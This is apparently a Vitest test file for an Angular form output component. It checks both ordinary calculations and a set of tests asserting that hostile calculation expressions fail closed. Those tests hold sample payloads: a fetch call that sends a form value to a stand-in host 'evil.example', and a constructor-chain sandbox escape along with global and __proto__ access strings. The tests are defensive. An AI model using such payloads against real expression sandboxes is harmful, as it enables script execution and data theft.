// @vitest-environment jsdom
import { provideZonelessChangeDetection } from "@angular/core";
import { TestBed } from "@angular/core/testing";
import { FormControl } from "@angular/forms";
import {
  BrowserTestingModule,
  platformBrowserTesting,
} from "@angular/platform-browser/testing";
import { PreformsEventService, FormService } from "@preforms/angular/core";
import { OutputCalculation, OutputField } from "@preforms/ts";
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { OutputComponent } from "./output.component";

function render(calculation: OutputCalculation, values: Record<string, unknown> = {}) {
  TestBed.resetTestingModule();
  TestBed.configureTestingModule({
    providers: [
      provideZonelessChangeDetection(),
      PreformsEventService,
      { provide: FormService, useValue: { values: () => values, readOnly: () => false } },
    ],
  });
  const fixture = TestBed.createComponent(OutputComponent);
  fixture.componentInstance.field = new OutputField({
    key: "out",
    for: ["a"],
    calculation,
  });
  fixture.componentInstance.control = new FormControl("");
  fixture.detectChanges();
  return fixture.componentInstance;
}

describe("OutputComponent calculation", () => {
  beforeAll(() => {
    TestBed.initTestEnvironment(BrowserTestingModule, platformBrowserTesting());
  });

  beforeEach(() => {
    vi.spyOn(console, "error").mockImplementation(() => undefined);
  });

  afterEach(() => {
    TestBed.resetTestingModule();
    vi.restoreAllMocks();
    delete (globalThis as any).__pwned;
  });

  it("calculates from form values", () => {
    expect(render("a * b", { a: 3, b: 4 }).output).toBe(12);
  });

  // API-5
  describe("a function calculation", () => {
    it("is called with the form values", () => {
      const calc = vi.fn((v: Record<string, any>) => v.a * v.b);

      expect(render(calc, { a: 3, b: 4 }).output).toBe(12);
      expect(calc).toHaveBeenCalledWith({ a: 3, b: 4 }, { row: undefined, index: undefined });
    });

    it("can do what the expression language cannot", () => {
      const cmp = render((v) => v.items.map((i: { qty: number }) => i.qty).join("+"), {
        items: [{ qty: 1 }, { qty: 2 }],
      });

      expect(cmp.output).toBe("1+2");
    });

    it("shows nothing and logs when it throws", () => {
      const cmp = render(() => {
        throw new Error("boom");
      });

      expect(cmp.output).toBeNull();
      expect(console.error).toHaveBeenCalled();
    });
  });

  // SAFE-1: a form definition from a server or user must not run arbitrary script.
  describe("hostile calculations fail closed", () => {
    it("cannot call fetch", () => {
      const fetchSpy = vi.fn();
      vi.stubGlobal("fetch", fetchSpy);

      const cmp = render("fetch('//evil.example/?c=' + a)", { a: "secret" });

      expect(fetchSpy).not.toHaveBeenCalled();
      expect(cmp.output).toBeNull();
      vi.unstubAllGlobals();
    });

    it.each(["window", "globalThis", "self", "document"])(
      "cannot reach %s",
      (name) => {
        expect(render(`${name}.__pwned = true`).output).toBeNull();
        expect((globalThis as any).__pwned).toBeUndefined();
        expect(render(`typeof ${name}`).output).not.toBe("object");
      },
    );

    it("cannot escape through constructors", () => {
      const cmp = render(
        "a.constructor.constructor('globalThis.__pwned = true')()",
        { a: {} },
      );

      expect(cmp.output).toBeNull();
      expect((globalThis as any).__pwned).toBeUndefined();
    });

    it("cannot reach the prototype chain", () => {
      expect(render("a.__proto__", { a: {} }).output).toBeNull();
      expect(render("a['__proto__']", { a: {} }).output).toBeNull();
    });
  });
});
